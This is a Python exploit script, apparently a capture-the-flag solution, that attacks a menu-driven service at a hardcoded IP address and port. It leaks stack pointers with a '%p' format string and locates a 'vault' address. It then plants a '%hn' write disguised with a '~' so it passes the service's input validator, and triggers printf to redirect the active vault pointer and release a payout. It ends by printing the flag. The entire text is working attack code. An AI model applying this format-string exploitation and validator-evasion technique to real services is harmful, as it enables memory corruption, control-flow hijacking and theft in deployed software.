import socket, re, sys

HOST, PORT = "67.207.84.236", 1337

def recv_until(s, marker, timeout=8):
    s.settimeout(timeout)
    data = b""
    try:
        while marker not in data:
            chunk = s.recv(65536)
            if not chunk: break
            data += chunk
    except socket.timeout:
        pass
    return data

def menu(s):
    return recv_until(s, b"6) exit\n> ")

s = socket.create_connection((HOST, PORT))
recv_until(s, b"> ")

# ---- Step 1: leak to find vault base ----
s.sendall(b"2\n"); recv_until(s, b"width> ")
s.sendall(b"7\n");  recv_until(s, b"note> ")          # width=7 (irrelevant)
s.sendall(b".".join([b"%p"]*14) + b"\n")
recv_until(s, b"> ")
s.sendall(b"3\n")
out = recv_until(s, b"[end review]")
recv_until(s, b"> ")
vals = [int(x,16) for x in re.findall(rb"0x[0-9a-f]+", out)]
leaked = vals[5:]   # varargs 6..14 (skip width,'R',bss,bss+2,bss+4)
print("[*] leaked tail:", [hex(v) for v in leaked])

# vault = base such that base+{0x7,0x13,0x21,0x2d} all present
offs = [0x7, 0x13, 0x21, 0x2d]
S = set(leaked)
vault = None
for v in leaked:
    for o in offs:
        base = v - o
        if all((base+oo) in S for oo in offs):
            vault = base; break
    if vault: break
assert vault, "could not locate vault"
print("[+] vault = 0x%x" % vault)

target = vault + 0x28
B = target & 0xffff
print("[+] active->vault target = 0x%x ; width B = %d (0x%x)" % (target, B, B))
assert (vault & 0xffff) + 0x28 < 0x10000, "carry edge - reconnect"

# ---- Step 2: plant %n payload (using ~ to dodge validator) ----
s.sendall(b"2\n"); recv_until(s, b"width> ")
s.sendall(str(B).encode()+b"\n"); recv_until(s, b"note> ")
s.sendall(b"%*c%h~\n")               # -> %*c%hn after sync
recv_until(s, b"> ")

# ---- Step 3: sync dispute cache: ~->n AND trust the snapshot ----
s.sendall(b"4\n"); recv_until(s, b"> ")

# ---- Step 4: review -> printf fires %hn, moves active vault ptr ----
s.sendall(b"3\n")
recv_until(s, b"[end review]")
recv_until(s, b"> ")

# ---- Step 5: finalize -> release payout ----
s.sendall(b"5\n")
final = recv_until(s, b"> ")
print("=== finalize output ===")
print(final.decode(errors="replace"))
m = re.search(rb"(bitctf|flag|ctf)\{[^}]*\}", final)
print("\n[FLAG]", m.group(0).decode() if m else "NOT FOUND")
s.close()
